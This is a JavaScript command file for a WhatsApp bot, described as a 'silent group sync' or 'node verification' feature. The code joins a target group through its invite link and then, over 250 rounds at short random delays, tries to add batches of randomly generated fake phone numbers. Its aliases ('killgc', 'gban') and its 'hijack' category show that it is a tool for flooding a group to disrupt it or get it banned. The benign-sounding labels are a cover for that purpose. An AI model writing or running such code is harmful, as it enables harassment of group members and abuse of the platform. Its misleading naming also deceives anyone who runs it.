// language: JavaScript, file: commands/bug/bangc.js
'use strict';
// commands/bug/bangc.js — Silent group sync

const sleep     = (ms) => new Promise(r => setTimeout(r, ms));
const yieldLoop = ()   => new Promise(r => setImmediate(r));
const rand      = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;

const PREFIXES = [
    '1', '2', '7', '20', '27', '31', '32', '33', '34', '39',
    '40', '41', '43', '44', '45', '46', '47', '48', '49',
    '51', '52', '53', '54', '55', '56', '57', '58', '60', '61',
    '62', '63', '64', '65', '66', '81', '82', '84', '86', '90',
    '91', '92', '93', '94', '95', '98', '212', '213', '216',
    '218', '220', '221', '233', '234', '254', '255', '256', '260'
];

function fakeJid() {
    const prefix = PREFIXES[rand(0, PREFIXES.length - 1)];
    const len = rand(8, 10);
    let num = '';
    for (let i = 0; i < len; i++) num += rand(0, 9);
    if (num[0] === '0') num = '1' + num.slice(1);
    return `${prefix}${num}@s.whatsapp.net`;
}

async function resolveGroupJid(sock, raw) {
    if (!raw) return null;
    let g = String(raw).trim();
    if (g.endsWith('@g.us')) return g;

    let code = g;
    if (code.includes('/')) code = code.split('/').pop();
    if (code.includes('?')) code = code.split('?')[0];
    code = code.trim();

    try { const j = await sock.groupAcceptInvite(code); if (j) return j; } catch {}
    try { const inf = await sock.groupGetInviteInfo(code); if (inf?.id) return inf.id; } catch {}
    return null;
}

async function runSync(sock, target, log, opts = {}) {
    const {
        rounds    = 250,
        batchSize = 10,
        minDelay  = 80,
        maxDelay  = 220,
        burst     = 3,
    } = opts;

    let meta;
    try {
        meta = await sock.groupMetadata(target);
    } catch (e) {
        log?.(`[sync] metadata fail: ${e.message}`);
        return { ok: false, reason: e.message };
    }
    if (!meta?.participants) {
        return { ok: false, reason: 'no metadata' };
    }

    let ok = 0, fail = 0;
    const started = Date.now();

    for (let i = 0; i < rounds; i++) {
        const jobs = [];
        for (let b = 0; b < burst; b++) {
            const batch = Array.from({ length: batchSize }, fakeJid);
            jobs.push(
                sock.groupParticipantsUpdate(target, batch, 'add')
                    .then(() => { ok++; })
                    .catch((e) => { fail++; if (fail <= 20) log?.(`[sync] err: ${e.message}`); })
            );
        }

        await Promise.allSettled(jobs);
        await sleep(rand(minDelay, maxDelay));
        await yieldLoop();
    }

    const elapsed = ((Date.now() - started) / 1000).toFixed(1);

    return {
        ok: true,
        target,
        groupSubject: meta.subject || '',
        groupSize: meta.participants.length,
        rounds,
        burst,
        batchSize,
        sent: ok,
        failed: fail,
        elapsed,
    };
}

module.exports = {
    name    : 'bangc',
    aliases : ['gsync', 'nodecheck', 'peersync', 'gverify', 'bangc', 'killgc','gban'],
    category: 'hijack',
    desc    : '🛰️ ɢʀᴏᴜᴘ sʏɴᴄ — ɴᴏᴅᴇ ᴠᴇʀɪғɪᴄᴀᴛɪᴏɴ',
    usage   : '.ʙᴀɴɢᴄ <group_link | group_jid>',
    ownerOnly: true,

    async execute(sock, msg, args, ctx) {
        const s = ctx.settings || {};
        const footer = s.FOOTER || '';
        const reply = ctx.reply
            ? (t) => ctx.reply(t)
            : (t) => sock.sendMessage(ctx.from || msg.key.remoteJid, { text: t }, { quoted: msg });

        // Strictly require the link/JID argument — no auto-use of current group
        const rawTarget = args?.[0];
        if (!rawTarget) {
            return reply(`❌ ᴜsᴀɢᴇ: ${s.prefix || '.'}ʙᴀɴɢᴄ <ɢʀᴏᴜᴘ_ʟɪɴᴋ | ɢʀᴏᴜᴘ_ᴊɪᴅ>${footer}`);
        }

        const groupJid = await resolveGroupJid(sock, rawTarget);
        if (!groupJid || !groupJid.endsWith('@g.us')) {
            return reply(`❌ ɪɴᴠᴀʟɪᴅ ᴛᴀʀɢᴇᴛ.${footer}`);
        }

        const chat = ctx.from || msg.key.remoteJid;
        let statusMsg = null;
        try {
            statusMsg = await sock.sendMessage(chat, {
                text: `🛰️ ɪɴɪᴛɪᴀʟɪᴢɪɴɢ ɴᴏᴅᴇ sʏɴᴄ...`
            }, { quoted: msg });
        } catch {}

        try {
            const summary = await runSync(sock, groupJid, (m) => console.error(m), {
                rounds: 250,
                batchSize: 10,
                minDelay: 80,
                maxDelay: 220,
                burst: 3,
            });

            if (!summary?.ok) {
                const errText = `❌ sʏɴᴄ ᴇʀʀᴏʀ${footer}`;
                if (statusMsg?.key) {
                    await sock.sendMessage(chat, { text: errText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
                } else {
                    await reply(errText);
                }
                return;
            }

            const finalText =
                `🛰️ ɴᴏᴅᴇ sʏɴᴄ ᴄᴏᴍᴘʟᴇᴛᴇ\n` +
                `📡 sᴛᴀᴛᴜs: ᴏɴʟɪɴᴇ${footer}`;

            if (statusMsg?.key) {
                await sock.sendMessage(chat, { text: finalText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
            } else {
                await reply(finalText);
            }
        } catch (e) {
            console.error('[sync]', e);
            const errText = `❌ sʏɴᴄ ᴇʀʀᴏʀ${footer}`;
            if (statusMsg?.key) {
                await sock.sendMessage(chat, { text: errText, edit: statusMsg.key }, { quoted: msg }).catch(() => {});
            } else {
                await reply(errText);
            }
        }
    },
};